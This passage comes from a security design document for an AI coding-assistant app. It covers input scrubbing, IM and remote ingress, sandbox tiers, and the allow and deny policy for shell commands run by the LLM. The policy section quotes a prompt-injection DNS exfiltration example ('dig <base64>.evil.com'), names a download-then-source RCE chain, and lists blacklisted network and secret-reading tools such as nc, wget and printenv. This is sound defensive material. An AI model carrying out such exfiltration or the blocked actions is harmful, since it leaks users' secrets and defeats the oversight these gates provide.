   │  Gate 4 · Output scrub (credential       │
   │         redaction)                       │
   │  Location: Rust run_shell stage 4        │
   │  Action: ~38 secret/PII regexes; whole   │
   │         PEM blocks                       │
   │  Failure mode: multi-layer nested      │
   │         encoding (single-layer b64/hex │
   │         covered by §7.9 rescan layer)  │
   │  Fallback: scrub still runs when user    │
   │         explicitly enables trusted read  │
   └──────────────────────────────────────────┘
       │
       ▼  (scrubbed output)
   Into LLM context
```

**Commands you type directly into the terminal do not pass through any gate** — that
is your shell, your responsibility.

---

## 4. Gate 0: User Input Guard

Runs in **two places** — the front-end `runAgent` entry and the Rust `llm_chat`
entry. Both runs use the same pipeline; **either side failing prevents raw text
from leaving**.

### 4.1 Order Matters: scrub first, truncate second

If you truncate first and then scrub, a secret could **land right on the truncation
boundary** and have half of it leaked to the LLM — the first half of the truncated
text would be the actual secret's prefix. scrub-first guarantees: any redacted span
is either fully preserved (`[REDACTED:private-key]`) or fully removed; it cannot be
cut in half.

Implementation:

- Front-end: `src/lib/userInputGuard.ts::applyUserInputGuard`
- Rust: `crates/kaya-core/src/llm/user_input_guard.rs::apply_user_input_guard`
- CLI: `crates/kaya-cli/src/input_guard.rs::guard`

### 4.2 32 KiB Hard Cap

`USER_INPUT_MAX_BYTES = 32768` (v1.2.3: 4096 → 65536 → 32768). The front-end and
Rust each have their own constant, locked in by a cargo tripwire + Vitest tests.
Truncation uses binary search on UTF-8 code points so emojis / surrogate pairs are
not cut in half.

### 4.2.1 Pasted Images Bypass the Text Guard (2026-10-02)

The base64 data of a pasted image **does not pass through this section's user
input guard**: it travels in `llm_chat`'s dedicated `ChatArgs.images` wire field
(same precedent as the `agent_target` prefix, which is appended after scrubbing)
and does not consume the 32 KiB text budget. Base64 image data is
indistinguishable in shape from a high-entropy secret — running the guard on it
would mis-redact and then truncate it, breaking the image; the real defense is
the Rust entry point's `validate_images` (`src-tauri/src/llm_commands.rs`):
per-image re-checks of count ≤ 4, decoded size ≤ 5 MB, and mime ∈ {png, jpeg,
webp, gif} (SVG is rejected: most endpoints do not support it and it can carry
scripts); violations return the `images_invalid:` sentinel, which the front-end
maps to a friendly message. Since 2026-11-12 a **32 MiB front-end live budget**
(`src/lib/imageBudget.ts`, counted as `dataURL.length` — deterministic
source-byte accounting) conservatively covers store message images + pending
drafts + the in-flight/failed-retry stash. The same budget gate runs on every
entry that adds an image reference: paste, send, retry, and mounting a
`retryImages` snapshot on an error banner. When it would exceed the limit, the
oldest eligible terminal-message payloads are evicted first (pending drafts
and the in-flight/retry source are never evicted), together with `retryImages`
snapshots that are not the current source (cleared as a whole, keeping the
persisted `retryHadImages` marker so a later retry is refused as "image is
gone"). Protection is per dataURL's newest in-message occurrence: older copies
of the same dataURL are still eligible, so repeated retries cannot keep
accumulating protected snapshots. If not enough eligible payload exists, the
new reference is rejected with an explicit message (a paste shows a toast;
send/retry/snapshot additions are not attached). Eviction only
drops the in-memory dataURL strong reference — it keeps the count placeholder
and the `path` metadata needed for "send to agent", never touches the Rust
conversation images or `tmp-images` files, and creates no new persisted field.
Rendering uses a per-image, persistent IntersectionObserver with **two-way**
visibility gating (2026-11-12 fix round 1): entering the viewport attaches the
full-quality `<img>`, leaving unloads it back to a same-size lightweight
placeholder — decoded RGBA memory stays bounded by the currently visible set
and does not accumulate across scrolling (a one-way "attach forever" gate
would let decode growth bypass the 32 MiB source budget). No objectURLs, no
remote fetching, no list virtualization.
The privacy boundary for images is guaranteed by
"the recipient = the model you selected" (see §2), not by the text scrubber.

### 4.3 Whole-Block PEM Redaction (2026-06-19 Incident)

> Incident postmortem: a user pasted a complete RSA private key. The old regex only
> matched the `-----BEGIN ... PRIVATE KEY-----` marker line, so **the entire base64
> body went straight to the LLM**, displaying in plaintext in the chat UI.

After the fix, `-----BEGIN ... PRIVATE KEY-----` + body + `-----END ... PRIVATE
KEY-----` are matched as a whole block (non-greedy body), and the entire key is
redacted as a single `[REDACTED:private-key]`. Supports 7 type variants: PKCS#8
unencrypted / RSA / OPENSSH / DSA / EC / ENCRYPTED / PGP. The Rust regex engine
does not support backreferences, so the 7 BEGIN/END pairs are enumerated as an
alternation. The type alternation is **optional** — it catches PKCS#8
(`-----BEGIN PRIVATE KEY-----`), which has no type prefix.

The Rust and TS sides share a single regex access entry point
(`crates/kaya-core/src/llm/scrub.rs::ssh_key_regex()`) to prevent the two sides
from drifting.

### 4.4 `originalBytes` Reflects the Raw Input

The UI prompt "original 5.0 KiB → 4.0 KiB" must use the **raw** input byte count,
not the post-scrub byte count — a single scrub pass can shrink a 5 KiB paste down
to 1 KiB (the PEM body is 4 KiB), and if the user sees "original 1 KiB" they will
think "I only typed 1 KiB". The regression test
`userInputGuard.test.ts::originalBytes reflects RAW input bytes` locks this
invariant.

### 4.5 Explicit UI Prompt on Hits

When a user message has a redaction hit, the UI renders a "Redacted" badge; on
truncation it shows "Truncated: original N KiB → M KiB". **The user knows exactly
what happened**, instead of "the system silently edited my words".

### 4.6 IM Channel Ingress (2026-08-22, v2.1.0; Slack added 2026-09-20)

Feishu / WeCom / Slack (2026-09-20) are the **second user-input ingress** besides the chat input
box: allowlisted users message the bot in the IM, and the local kaya LLM
processes the message and streams the reply. The ingress changed; the defenses
did not — every inbound message still goes through the **same five-gate
pipeline**:

- **Gate 0 runs as usual**: before entering the agent loop, each message passes
  the same `user_input_guard` (scrub-first → truncate 32 KiB); tool calls still
  go through policy → safety → isolated execution (a separate `zsh -f -c`
  subprocess) → output scrub. Conversation content routes through the local
  model gateway (§7.11; fail-closed with no direct bypass) only to the LLM
  provider path you picked (BYOK to the selected provider, built-in to yunhou
  `/chat`); kaya itself transits no
  third party. The isolated-execution subprocess environment comes from the
  same source as the desktop — the boot-captured, per-value Strict-scrubbed
  env snapshot (§6); since 2026-09-07 IM and desktop share the **very same**
  snapshot (previously the IM side had an empty snapshot and subprocesses only
  inherited kaya's parent-process env). The subprocess-visible environment is
  thus exactly on par with the desktop — a deliberate alignment within the
  "IM == desktop chat" contract.
- **Admission allowlist (strangers denied by default)**: admission is by
  platform user identity — Feishu takes an open_id (`ou_` prefix), WeCom a
  member userid, Slack a member ID (`U` prefix, 2026-09-20). Messages from
  users not on the list are **dropped outright**:
  no LLM, no turn, no conversation record. A channel cannot start with an
  empty list — without admission control, anyone could make the LLM execute
  commands on this machine.
- **Coding capability under the same master gate + grant gates** (2026-08-22
  mirror alignment): the IM turn's tool table matches the full desktop set,
  but `terminal_write` is registered only when the coding-mode master-switch
  snapshot is on, and before execution it still checks the per-tab grant table
  + per-minute write budget (the same checkpoints as the desktop);
  `agent_config` edits still go through the shared grant gate — without a
  grant only a grant request is emitted, nothing is written to disk. On
  Feishu / Slack, grant decisions are made via **interactive cards (buttons)**
  (2026-08-22 P2 / 2026-09-20,
  see §4.7); WeCom has no cards this round — decisions are still made on the
  desktop, and the IM side cannot self-authorize.
- **Credentials live only in macOS Keychain**: the Feishu App Secret / WeCom Secret / Slack dual
  tokens (app-level `xapp-` + bot `xoxb-`, 2026-09-20) are written to
  the system keychain on save — never to a file on disk, never read back into
  the UI, and never sent to any LLM provider along with conversation content.
- **Long connections go straight to the platform**: Feishu uses the official
  WebSocket long connection (open-lark), WeCom uses `wss://openws`, Slack uses
  Socket Mode WSS (the app-level token exchanges for a URL via
  `connections.open`, 2026-09-20) — **no
  public IP or callback server is needed**, and there is no third-party relay;
  `~/.kaya/channels/sessions.json` maps conversations. Kaya restores a mirror recipient only when the account, deployment, channel, app, bot credential and allowlist match the saved binding. With no verified record, it waits for the next allowed incoming message. IM sessions reuse the existing conversation
  JSONL persistence (`~/.kaya/conversations`, see §8). **Stated honestly**:
  the channel ingress is not yet wired into the audit JSONL — the audit trail
  has no IM inbound/outbound rows; the gap is planned to be closed in a later
  round. The five gates themselves do not depend on the audit log and run
  gate-by-gate in the IM pipeline as usual.

### 4.7 IM Channels and Mirroring (2026-08-22)

Mirroring is an **optional enhancement** on top of §4.6 that widens the
"conversation content leaves the machine" boundary from one path (the LLM
provider) to two — so everything is off by default and explicitly opt-in:

- **Mirroring = the project's only new content-egress path, off by default**.
  Before it is enabled, conversation content leaves the machine only toward
  the active LLM provider; after "desktop → IM mirroring" is enabled, the
  desktop chat's message stream (including the echo of your own input,
  "You: …") is pushed in real time to the IM chat you designate. After an
  ordinary desktop message is submitted, Kaya rechecks the mirror setting,
  original channel instance and recipient before opening a card or echoing
  input. Startup failure or explicit rejection produces neither. The toggle
  lives in Settings → IM Channels and can be flipped while running
  (`channel_set_mirror`); turning mirroring off does not break the binding —
  re-enabling resumes mirroring to the original chat without re-notifying.
- **Both mirror directions share the same outbound pipeline**: desktop → IM
  goes through FanoutSink reusing ChannelEventSink (the same rendering /
  throttling / egress as IM turns); IM → desktop fans the IM turn's events
  out to the WebView (the same sink implementation as desktop llm_chat).
  Content has already passed gate-4 output scrub at the source turn (desktop
  turns at the user's configured level, IM turns fixed at
  `ScrubLevel::Strict`); the mirror outbound pipeline itself does not scrub
  again.
- Model history follows the resolved runtime, route, and entry point.
  A mirrored conversation shares its display and events. Each model request
  and tool step reads its own history. Older messages without route evidence
  remain visible in the conversation.
- **Feishu / Slack grant cards are equivalent to desktop grant cards** (2026-08-22
  P2; Slack added 2026-09-20, Block Kit interactive buttons): terminal_write /
  agent_config edit grant requests render in Feishu / Slack as
  interactive cards with "Approve / Deny" buttons, and decisions are written
  to the **same grant store shared with the desktop** — what the IM approves
  the desktop honors, and vice versa; there is no second authorization state.
  Security boundary: the operator must be verbatim on the admission allowlist
  (the same gate as inbound messages; stranger callbacks are silently
  dropped); button fingerprints are assembled locally, and callback parse
  failures always fail closed; decisions are recorded in app_log, with the
  operator recorded by length, not content. The card detail's target display
  name is a composed recognizable label (running-instance ID + project tag /
  cwd tail; since 2026-10-01; the cwd basename is process metadata, same
  caliber as notification excerpts); title / path components are stripped of
  control characters and markdown metacharacters before egress, and the
  fingerprint still uses the raw paneId, decoupled from the display label.
- **Proactive agent-status notifications** (2026-08-22 P3): while mirroring
  is on, state changes of the coding agent in a bound tab (waiting for input
  / idle-done / came online / exited) are proactively pushed to the mirror
  chat, in zh/en per the channel's language snapshot. The screen excerpt in
  the notification is the **same already-scrubbed text** used by the desktop
  "pending decision" bar (the watcher passes it through the same scrub_text
  pipeline before emitting) — not a new content egress; per (tab, kind)
  cooldowns (60s / 300s / 30s) prevent notification storms; push failures are
  all silent and never affect the watcher or the IM main link.
- **The IM tool table is aligned with the full desktop set** (2026-08-22
  mirror alignment): terminal_read / terminal_write / agent_config /
  task_list share the same stores as the desktop (terminal history / writer /
  grant / abort tables / task-list snapshot). `terminal_write` remains
  governed by the coding-mode master switch — **the master switch is an
  atomic flag shared between desktop and channels; flipping the desktop
  switch writes through to the channel side immediately via
  `channel_set_coding_mode` and takes effect on the next IM turn**; writes
  themselves remain bound by the per-tab driving grant.
- **Stated honestly (WeCom limitation)**: WeCom's mirror echo (UserEcho) and
  proactive notifications depend on an active callback registration (in
  pure-desktop scenarios with no IM turn in flight, outbound messages may be
  **silently lost**); this round only Feishu was verified on a real device —
  WeCom mirror capability is code-aligned but not acceptance-tested on a real
  device.
- **Restricted file access & Codex native isolation boundaries**. IM file tools and the initial desktop tool set enable `restrict_sensitive_reads`. This blocks sensitive Kaya paths such as `codex/`, `codex-runtime/`, `memory/`, `audit/`, `conversations/`, `channels/`, `remote/`, `debug/` and `tmp-images/`. Temporary desktop threads have neither `run_shell` nor `git_remote`. Directory listings still check resolved paths. On Apple silicon Macs, once native capabilities are active on the system Codex main slot (`kaya:system-chat`), turns run under three isolation tiers: (1) **ordinary persistent writable turns bound to a non-protected `project_root`** (`AskWorkspace` default / `AutoWorkspace` / `FullAccess`) run in `NativeDirect` via read-only APFS CoW staging and single-pass `ring` hardware SHA-256 verification, forced onto the local `kaya_gateway` (CLI `-c` overrides, allowlisted `child_env` stripping upstream keys/proxies, `auth.json` writes and inherited `projects` trust disabled, `approvals_reviewer = "user"` pinned, `[sandbox_workspace_write]` rebuilt per `project_root` with `exclude_slash_tmp = true`, `exclude_tmpdir_env_var = true`, and `network_access = false`, re-verified via `config/read(cwd)` on handshake and warm reuse); `mcp_servers`/`plugins`/`marketplaces` from `~/.codex/config.toml` load only when `codex_allow_external_ecosystem` is explicitly enabled (default `false`) and not read-only, and `~/.codex/skills` is mounted via `skills/extraRoots/set` only when non-symlink and canonicalized inside the user home; (2) **main-slot turns in `ReadOnly` mode or without a bound project (`project_root == None`)** enforce `ReadOnlySeatbelt` (zero MCP/plugins, zero `remote_bridge`, external ecosystem disabled, restricted read-only host tools including `list_dir`, no writes or approval escalation, forced process rebuild when switching from prewarmed or writable mode to read-only); (3) **temporary isolated turns** (images / Coding read-only reports / supervision context / provider handoff summaries / active local AGY) run in the dedicated `kaya:system-chat-temp` slot under `TemporarySeatbelt` (`native_protocol = false`, reclaimed after 8 minutes idle) without evicting the resident main slot. All five native interactive approval/prompt kinds accept responses only from server-verified `"main"` window interactive desktop turns, and changing permission mode after a session-level grant forces a sidecar rebuild; in-flight turns finish uninterrupted on their read-only clone during system Codex upgrades while 60s idle checks or Agent Hub updates trigger graceful hot-swap and background zero-LLM prewarm. Cross-device v2 remote nodes do not run models or offer general file reading. The **local state of cloud usage uploads**
  (`~/.kaya/usage/upload-<deployment>.json` and its atomic-write temp file
  `usage/upload-<deployment>.json.tmp`, holding the account id, device id and provider
  dimension mapping) is denied the same way — IM channel turns may not
  read it away. **The `usage/` subtree is judged per path, admitting only
  the usage event files**: the directory itself (an explicit-path
  recursive read `grep -r x ~/.kaya/usage`, or a bare recursive search
  with cwd set to that directory), the state files, the atomic-write temp
  file, the cross-process lock file, and every wildcard form that would
  match them (`~/.kaya/usage/*`, `upload.json*`, `upload-*.json*` — the lexical layer cannot
  expand wildcards, so blocking exact paths alone does not hold) are all
  denied. The **usage event files**
  (`usage/events-YYYY-MM-DD.jsonl`, counts plus provider / model
  identifiers only) remain readable, and the `usage/` subtree is **not**
  on the sensitive-directory list. Restricted tools block access to shared Codex data, audits and conversation files. Directory listings also check the resolved path. IM requires an approved sender and does not permit scheduling, task creation or changes to the cross-agent queue.

### 4.8 Remote Access (Cloud Relay) (2026-09-15, Phase 1)

Remote access (Settings → Remote access) is the **third user-input ingress**
besides the chat box and the IM channels, and the second path — after IM
mirroring — on which conversation content leaves the machine. It shares the
mirror's positioning: **off by default, explicit opt-in**, with the relay
disclosure stated next to the enable toggle ("conversation content is relayed
through yunhou servers — in-memory pass-through only, never persisted").

- **Relay server posture (verifiable in code)**: in-memory routing only — it does
  not parse payloads, does not persist any frame, and its access logs contain no
  payload and no user_text; all traffic is WSS (TLS); rooms are hard-isolated by
  user_id (only browser clients under your own account can reach your device);
  relay tickets are minted from the access_token via `POST /relay/ticket` and are
  **short-lived at 5 minutes** (renewal doubles as the entitlement re-check —
  paid-access loss converges to a disconnect within ≤6 minutes). Even if the
  relay were compromised, an attacker would only see the live stream inside TLS
  and in memory — no history to exfiltrate (same posture as the /chat proxy: the
  server can see what it forwards, but never writes it down). **API keys never
  transit the relay.** The desktop sends remote chat requests through its local
  model gateway, which uses BYOK keys from the system keychain solely for
  provider authentication headers. The gateway checks session status, turn
  cancellation, route and credentials before each upstream attempt.
- **The 5 gates are isomorphic**: messages initiated remotely go through the
  **exact same pipeline** as desktop / IM — the `channels::handle_inbound`
  ingress → the same `user_input_guard` (scrub-first → truncate at 32 KiB) →
  tool calls still pass policy → safety → isolated execution (a separate
  `zsh -f -c` subprocess) → output scrub. The scrub level matches the desktop
  Normal tier (Balanced) — the remote operator is the device owner, unlike the
  IM Strict tier (aimed at allowlisted IM senders).
- **A single grant state**: the remote side can approve / deny terminal_write /
  agent_config edit grant requests; decisions are written to the **same grant
  store shared with the desktop** — approvals made remotely are honored by the
  desktop and vice versa; there is no second authorization state (isomorphic to
  the Feishu approval cards). terminal_write remains gated by the coding-mode
  master switch + per-tab grant + per-minute write budget (the same checkpoints
  as the desktop).
- **Paid gate on both sides**: kaya's `remote_enable` enforces
  `require_paid_access("remote")`, and the relay's `/relay/ticket` issuance
  enforces the same entitlement — there is no false "relay rejected but kaya
  shows enabled" state; `remote_disable` is **always allowed** (fail-safe —
  downgraded or logged-out users can always turn it off; no "on but can't turn
  off" stuck state).
- **Local storage**: the device identity (random ULID + display name) and the
  persisted enabled flag live in `~/.kaya-host/remote-access/device.json` on Apple Silicon Macs and `~/.kaya/remote/device.json` elsewhere (atomic write,
  0o600); the device name is display-only on the remote side. Relay tickets and
  access_tokens are never persisted (the access_token is memory-only; the
  refresh_token lives in macOS Keychain).
- **Stated honestly (audit gap)**: remote turns reuse the IM `handle_inbound`
  pipeline, so in-flight turn origins are also recorded as `TurnOrigin::Im`
  (no dedicated Remote variant yet); as with the IM channels (§4.6), remote inbound/outbound turns are not yet written to the
  audit JSONL — the gap is planned to be closed in a later phase. The 5 gates
  themselves do not depend on the audit log and run gate-by-gate in the remote
  pipeline as usual.

### 4.9 Cross-Device Collaboration (Single-Brain + Remote Node v2, 2026-11-30)

Cross-device collaboration (Settings → Cross-device collaboration) uses a **Single-Brain + Lightweight Remote Node (`v2`)** architecture: the local Kaya instance you interact with on desktop or through IM channels is the sole brain; other online desktop machines signed into the same account act strictly as scoped, lightweight observation/execution nodes (**no LLM execution, no cross-device chat sessions, no peer-side chat history echo, and no dependency on remote Chat model configuration**). Transport reuses the cloud relay channel (on-demand connection condition: `spa_enabled || peers.enabled`, gated by `require_paid_access("remote")`; logout or account switching immediately stops the relay and wipes all in-memory peer state) — the relay remains a dumb pipe: it never parses payloads, never persists frames, and records no payload in access logs; peer frames use a strongly-typed `"kind":"peer"`, `v: 2` envelope (`PeerEnvelopeV2`) isolated from `RemoteInbound` (SPA), with no `v1` backward compatibility (peers with `v != 2` are flagged incompatible with an upgrade prompt and their payloads are not parsed). **Transport trust boundary**: `v2` currently relies on WSS (TLS) transport encryption, account authentication, and relay-server sender stamping (`from_device_id` / `from_client_id` overwritten by the relay server), and does **not** currently provide device-level end-to-end encryption (E2EE) or end-to-end cryptographic frame signing (`sig` and `enc` on `PeerEnvelopeV2` remain reserved as `None`).

- On Apple Silicon Macs, Kaya stores device identity, browser access settings and peer permissions outside the Chat workspace. The first upgrade creates a new device ID with remote access off. Re-enable remote access and reauthorize devices and projects as needed. Files in the previous workspace are left in place.
- When the device ID changes, Kaya flags unfinished local work for review. If the ID changes again, even previously claimed records require another review. Kaya retains the original execution source and delivery status. Claiming changes only the owner of the record, which is for observation only. It does not resend instructions, transfer execution claims or restore project, agent or remote access. Cross-device work cannot be claimed this way.
- **Off by default and zero unauthorized outbound broadcast**: `~/.kaya-host/remote-access/peers.json` on Apple Silicon Macs and `~/.kaya/remote/peers.json` elsewhere (v2 schema, protected by an `fs2` file lock + `O_NOFOLLOW` + `fchmod(0o600)` atomic write; corrupt files are treated as disabled) defaults `enabled` to `false`. When `enabled == false` or a peer is not whitelisted (`mode == off`), the node emits **zero outbound `AgentEvent` frames** (it only sends a minimal `Hello` discovery frame containing the structurally sanitized `device_name` and `protocol_v: 2` to same-account online devices — **never** the local installed-agent catalog) and rejects all `ReadRequest` / `WriteRequest` frames with `AccessDenied` (metadata-only peer frame diagnostics are opt-in via `KAYA_PEER_DIAG=1` under app_log tag `peer`, alongside throttled metadata-only `peer_send_failed` outbound warn logs). Only when `enabled == true` and a peer is authorized does the node **directedly push** scoped non-AGY `AgentEvent` updates to that peer (never room-wide broadcast).
- **Two-level effective access & local-agent scoping**: Each same-account peer is configured with a 3-way mode (`off` / `observe` / `control`) and scoped to **B's local** non-AGY collaborative agent list (empty array = all local non-AGY collaborative agents; `antigravity-cli` is stripped on save and rejected on load). Migration from legacy `peers.json` (v1) follows zero privilege escalation: `allow_host_chat = true` migrates only to `observe`, and legacy `auto_grant` is discarded. Downgrading a mode or narrowing agent scope immediately revokes matching in-memory grants and pushes `Exited` frames to clear remote projections.
- **`observe` vs `control` boundary (decoupled from remote `coding_mode`)**:
  - `observe`: pushes scoped `AgentEvent` summaries and serves `ReadRequest` (`Screen` / `Report` / `StateSnapshot`); rejects all `WriteRequest` frames (both menu answers and terminal input).
  - `control`: in addition to `observe`, serves `WriteRequest::Input` and explicit `WriteRequest::MenuAnswer` clicks (`'1'..='9'` + exact `generation` + one-use `waiting_token`, re-verified inside `PaneWriteDomain` and `writer.lock()` and consumed atomically immediately before `write_all`). Whether node B accepts remote control is governed solely by `peers.json` (`enabled && mode == control && agent_in_scope`) plus runtime per-instance grants, without requiring `coding_mode` on B's desktop chat; B's local `automation-scopes` pause fences and foreground double-sampling remain 100% enforced.
- **In-memory per-instance grants without disk mutation**: Node B's `RemoteGrantStore` keys runtime write approvals strictly by the in-memory tuple `(source_device_id, pane_id, agent_id, generation)`, which is invalidated immediately on tab close, agent exit/replacement (`generation` change), peer disconnect, or `peers.json` downgrade. An unauthorized `WriteRequest::Input` returns `NeedGrant` and surfaces device-badged one-shot approval cards on A/B desktops and Feishu interactive cards synchronized via `GrantSync`. The `GrantSync` wire protocol contains **no `remember_scope` field**, preventing remote actions on A from ever rewriting B's `peers.json` on disk.
- **Strict AGY exclusion across peer, IM, and Remote SPA**: `antigravity-cli` (AGY) is excluded from all outbound `AgentEvent` frames, `ReadRequest` / `WriteRequest` handling, `RemoteAgentRegistry` projections, `peers.json` agent scoping, and all peer / IM / Remote SPA `agent_situation`, `terminal_read`, `agent_state`, and `agent_report` paths (`allow_local_agy = false`, `include_local_agy = false`; `native_tab_fg_agy_probe` fails closed as `Indeterminate` on real PTYs missing a valid `shell_pid` as well as live real-PTY `Indeterminate` foreground probes, and `terminal_list_probe` continues traversing the remaining bounded ancestor chain or subtree when individual nodes have `started == 0` or missing metadata) — zero projection, zero reads, and zero writes across those boundaries. Only pure local desktop chat without IM mirror or Remote SPA fanout (including Codex main chat and desktop-isolated AGY Coding read-only reports) can read-only observe live verified local AGY status and terminal output without any write permission; the local AGY read-only status block is injected only as an ephemeral per-turn prefix into desktop LLM requests (never written to shared `ConversationStore` / `list_meta` or fanned out via `UserMessageCommitted` to IM mirror or Remote SPA), ordinary desktop turns attached to an IM mirror or Remote SPA disable local AGY situation and tools (`allow_local_agy = false`), Coding read-only reports involving local AGY run desktop-only (no IM mirror sink, no Remote SPA sink, and no shared `ConversationStore` persistence), and all non-AGY Coding reports reusing the shared `ConversationStore` unconditionally fix `allow_local_agy = false`; Remote SPA `AuditSessionsSource::read_session` filters out local AGY report turns and tool events touching local AGY (keeping local desktop `audit::io::read_session_in` intact).
- **Privacy scrubbing, byte caps & cross-generation log baseline isolation**:
  - Free-form text leaving the machine (screen tails, scrollback reports, excerpts, menu option labels, status lines, `cwd`, `project`, write previews) first reconstructs line overwrites (`clean_terminal_text`), then passes `ScrubLevel::Balanced` (or `ScrubLevel::Strict` on both exit B and entry A when the caller sets `strict_scrub = true`, such as Coding Mode read-only reports), and is truncated at UTF-8 char boundaries so the total payload including any truncation notice stays strictly `Screen <= 8 KiB` and `Report <= 64 KiB` (default 32 KiB).
  - The decoder rejects `Hello` frames whose raw device name exceeds 128 Unicode code points or contains control characters or line separators. `Presence` falls back to `device_id` for invalid names. Desktop labels remove invisible bidi and zero-width format characters, including ALM (U+061C), and use `device_id` if the result is empty. Model context and tool output use the turn's scrubbing level, and Feishu authorization cards use `Strict`. These outputs scrub the name before limiting its length. Coding reports scrub their free-text fields before truncation as well.
  - **Cross-generation scrollback baseline isolation.** `SCROLLBACK_FILES` tracks a monotonic cumulative byte offset per tab across 10 MiB log rotations. A live PTY needs proof that its kernel read buffer has drained before it can establish a baseline for `(pane_id, generation)`. Remote `ReadRequest(Report)` returns new bytes after that baseline. When proof is unavailable, including on Windows ConPTY, or when no new data has arrived, the response points to live `terminal_read`.
  - **Account boundary.** Signing out or switching accounts clears discovered device labels, including offline labels, and remote agent summaries. The desktop discards delayed projection frames at or below the new watermark.
- **`RemoteInbound` single-hop & security hardening**:
  - The relay server overwrites `from_device_id` / `from_client_id`. `PeerPump` positively requires `from_device_id.is_some() && from_client_id.is_none()` and `from_device_id != self_device_id`; `RemoteInbound` (SPA, mounted only when `spa_enabled == true`) positively requires `from_client_id.is_some() && from_device_id.is_none()`, validates every inbound `conversation_id` with `validate_session_id` to prevent path traversal, and injects `remote_bridge: None` so browser SPA stays strictly single-hop without A→B proxying.
  - `~/.kaya-host/remote-access/device.json` on Apple Silicon Macs and `~/.kaya/remote/device.json` elsewhere reads/writes are protected by cross-process file locks and return explicit errors on corruption rather than silently minting a new ULID. Diagnostic and warning logs remain strictly metadata-only (device IDs, frame types, request IDs, fixed error codes), with zero body text and zero credentials.

---

## 5. Gates 1 + 2: Policy + Safety Gates

LLM-invoked `run_shell` goes through the first two stages of the Rust 4-stage
pipeline:

### 5.1 Policy (capability policy, 3 semantic tables + 7 deny categories)

Source: `crates/kaya-core/src/llm/policy.rs` (308 cargo tests, re-measured 2026-10-15 for release). Since round-67 (2026-07-05), the capability policy is **no longer a binary allow/deny-list structure** — it's **3 semantic tables (METADATA / STREAM_TRANSFORMERS / FILE_READERS) + a permanent blacklist + an allowlist-miss catch-all**, and the deny reason carries a structured `[stage:subcategory]` prefix (see §5.1.1). The system prompt (`policy_prompt::render_allowed_section_*`) and the run_shell tool description (`tools/run_shell.rs::rules_prose`) are generated from the same data source — single source of truth, no drift.

- **trusted_download sub-stage (round-57, 2026-06-28)**: The LLM can use
  `curl -o ~/.kaya/<file> URL` to download external context into the trusted
  root. `-o` / `--output` / shell-redirect `>` parses the write target; suffixes
  pass a safety check (`.sh` / `.py` / `.exe` / `.dmg` / etc. are rejected; see
  `BLOCKED_DOWNLOAD_EXTS`); the URL must be http(s) and must not point at a
  loopback / link-local / cloud-metadata host (SSRF). **v2.1.10 review
  M-sec-1 tightening**: trusted downloads reject `-L` / `--location` —
  following a 302 redirect would bypass the first-hop URL vetting; to follow
  a redirect, issue a separate call so every hop is vetted. **New privacy
  surface**: the downloaded bytes do not
  flow into the LLM directly — only a subsequent `cat` by the LLM reads them back
  via trusted_read; the file lands at a user-visible path, which the user can
  inspect or delete at any time. **2026-10-04 review M4 tightening**: inside the
  root with a safe extension is no longer enough — a write target under a
  **control-plane relative path** (`agent-overrides.json` /
  `model-library.json` / `version.json`, and the `agents.d/` / `agent-runtimes/` / `channels/` /
  `remote/` / `conversations/` / `audit/` / `memory/` / `docs/` / `terminal/` /
  `history/` / `logs/` / `debug/` / `tmp-images/` subtrees) is always denied
  (`[policy:trusted-download-miss]`, same list as shell redirects): these files
  define kaya's own behavior and security semantics (the agent-recognition
  allowlist, model bindings, channel sessions, the local docs injected into the
  system prompt, and the audit/memory/conversation records), so letting a
  public-network payload overwrite them would let an attacker redefine the
  protection semantics. Reads remain subject to sensitive path checks.
  Lexical checks cannot establish the actual target of a link. IM and remote
  `run_shell` require bare command names and reject backslash escapes on Unix.
  Checked paths containing `$` after home expansion are rejected. On macOS,
  Seatbelt prevents restricted commands from following symlinks inside the
  trusted root, including directories and output redirects. It also blocks
  access to `terminal` and its dot-suffixed backups at that root. There is no
  unsandboxed fallback. Other platforms lack that extra protection. Restricted
  metadata queries fail closed if the credential directory check lacks the home
  directory or cannot normalize the path. The desktop
  workspace cannot create hard links. Its audit records are marked separately:
  the restricted command allowlist cannot reconstruct historical workspace
  grants or filesystem state. See
  [`docs/superpowers/specs/2026-06-28-trusted-download-design.md`](./superpowers/specs/2026-06-28-trusted-download-design.md)
  for details.

  > Windows: in PowerShell `curl` is an alias for Invoke-WebRequest; trusted download teaches/uses the explicit `curl.exe` form (after `table_base_key` strips the `.exe` suffix for normalization it still hits the same `curl` allowlist entry, 2026-08-25 W2).

- **3 semantic tables** (round-67, see §5.1.1): **METADATA** (`ls` / `ps` / `df` / `uname` etc., pure metadata, always allowed), **STREAM_TRANSFORMERS** (`head` / `sort` / `grep` / `awk` etc., always allowed in non-first pipeline positions; first position allowed with no file arg or a file under `~/.kaya/`), **FILE_READERS** (`cat` / `xxd` / `strings` / `base64` etc., only allowed when the file is under `~/.kaya/`). `cat` / `xxd` / `strings` / `base64` are **conditionally allowed** under `~/.kaya/` (trusted_read), not unconditionally blacklisted. **v2.1.10 review C1 tightening**: `source` was removed from FILE_READERS — `source <file>` *executes* the file rather than reading it, and combined with trusted download it formed a no-confirmation RCE chain; it now always falls to allowlist-miss deny (the `. file` form stays blocked by the dot-source blacklist). **2026-10-08 hardening (the CVE-2025-55284 class of channel)**: `ping` / `traceroute` / `nslookup` / `dig` / `host` were removed from METADATA — these 5 DNS/network diagnostic commands were previously allowed unconditionally (arguments unexamined), and an injected payload could encode context data into DNS subdomains (`dig <base64>.evil.com`) for exfiltration; the scrubber is regex-based, so base64-encoded secrets can slip past it into the context and then out through these commands. After Anthropic's CVE-2025-55284, Claude Code moved the same class of tools out of its default allowlist. Network diagnostics are not part of the LLM's capability surface (kaya is a coding assistant); removal means they all fall to `[policy:allowlist-miss]` deny (fail-closed — exactly the intended semantics). Neighboring legitimate commands (`netstat` / `ss` / `route` etc.) are unaffected, with regression tests locked for all three OS flavors.
- **Permanent blacklist** (never allowed, deny prefix `[policy:blacklist]`): shell escape / `eval` / `exec` / `xargs` / `curl` (outside trusted_download) / `wget` / `nc` / `env` / `printenv` / `set` / `export` / `pbcopy` / `screencapture` / `open` / `history` / etc. **Attribution note**: `rm` / `sudo` are denied by the safety layer's DANGEROUS patterns (`[safety:dangerous]`), `osascript` by the safety layer's OPERATION patterns (`[safety:operation]`), and `tee` — after round-67 removed it from STREAM_TRANSFORMERS — falls into `[policy:allowlist-miss]`; none of these four live in the policy-layer permanent blacklist.
- **Pipeline-segment awareness**: In `du | sort | head`, `sort` / `head` in
  non-first positions are "pure byte-stream transformers" and **do not** trigger
